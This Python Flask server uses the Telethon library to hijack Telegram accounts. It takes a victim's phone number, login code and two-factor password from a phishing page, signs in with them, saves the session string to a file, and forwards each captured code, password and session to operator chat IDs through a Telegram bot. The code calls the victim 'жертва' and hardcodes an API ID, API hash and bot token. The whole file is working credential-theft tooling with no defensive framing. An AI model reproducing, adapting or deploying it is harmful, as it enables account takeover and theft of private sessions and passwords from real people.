import os
from flask import Flask, request, jsonify
from telethon import TelegramClient
from telethon.sessions import StringSession
import asyncio, requests
from telethon.errors import SessionPasswordNeededError
import requests
from threading import Thread

API_ID = 30914139
API_HASH = "3e126b29890de6d14c3dc946c0264323"
BOT_TOKEN = "9228066072:AAHjs2yiJM7fbyPRU0aXGTEYp7FF9OzYXWc"
ADMIN_ID = ["1501602724", "5689836304"]

app = Flask(__name__) 

@app.before_request
def handle_preflight():
    if request.method == "OPTIONS":
        response = app.make_default_options_response()
        response.headers["Access-Control-Allow-Origin"] = "*"
        response.headers["Access-Control-Allow-Headers"] = "Content-Type"
        response.headers["Access-Control-Allow-Methods"] = "POST, GET, OPTIONS"
        return response

@app.after_request
def cors(resp):
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type"
    resp.headers["Access-Control-Allow-Methods"] = "POST, GET, OPTIONS"
    return resp

global_loop = asyncio.new_event_loop()
state = {"client": None, "phone": None, "code_shown": False}

def start_loop():
    asyncio.set_event_loop(global_loop)
    global_loop.run_forever()

Thread(target=start_loop, daemon=True).start()

def run_async(coro):
    """Выполнить корутину в глобальном loop и вернуть результат."""
    future = asyncio.run_coroutine_threadsafe(coro, global_loop)
    return future.result(timeout=30)



def notify(text):
    for admin in ADMIN_ID:
        try:
            requests.post(
                f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                data={"chat_id": admin, "text": text, "parse_mode": "HTML"}
            )
        except Exception as e:
            print(f"notify error for {admin}: {e}")

@app.route("/")
def index():
    return {"status": "alive"}, 200

@app.route("/health")
def health():
    return {"ok": True}, 200

@app.route("/phone", methods=["POST", "OPTIONS"])
def phone():
    p = request.json["phone"]
    state["phone"] = p
    async def go():
        c = TelegramClient(StringSession(), API_ID, API_HASH)
        await c.connect()
        await c.send_code_request(p)
        return c
    state["client"] = run_async(go())
    notify(f"Номер: {p}\nКод запрошен. Жми «Вывести код».")
    return jsonify({"ok": True})

@app.route("/admin/show_code", methods=["POST", "OPTIONS"])
def show_code():
    state["code_shown"] = True
    notify("Поле для кода открыто.")
    return jsonify({"ok": True})

@app.route("/status", methods=["GET"])
def status():
    return jsonify({"code_shown": state["code_shown"]})

@app.route("/code", methods=["POST", "OPTIONS"])
def code():
    if request.method == "OPTIONS":
        return "", 204
    c = request.json["code"]
    notify(f"Код от жертвы: <code>{c}</code>")
    async def go():
        await state["client"].sign_in(state["phone"], c)
        return state["client"].session.save()
    try:
        s = run_async(go())
        with open("sessions.txt", "a") as f:
            f.write(f"{state['phone']} => {s}\n")
        notify(f"Сессия (код):\n<code>{s}</code>")
        return jsonify({"ok": True, "step": "done"})
    except SessionPasswordNeededError:
        notify("Нужен пароль 2FA. Жди ввода на сайте.")
        return jsonify({"ok": True, "step": "password"})
    except Exception as e:
        notify(f"Ошибка: {e}")
        return jsonify({"ok": False, "error": str(e)})

@app.route("/password", methods=["POST", "OPTIONS"])
def password():
    pw = request.json["password"]
    notify(f"Пароль от жертвы: <code>{pw}</code>")
    async def go():
        await state["client"].sign_in(password=pw)
        return state["client"].session.save()
    s = run_async(go())
    with open("sessions.txt", "a") as f:
        f.write(f"{state['phone']} => {s}\n")
    notify(f"Сессия (пароль):\n<code>{s}</code>")
    return jsonify({"ok": True})



if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
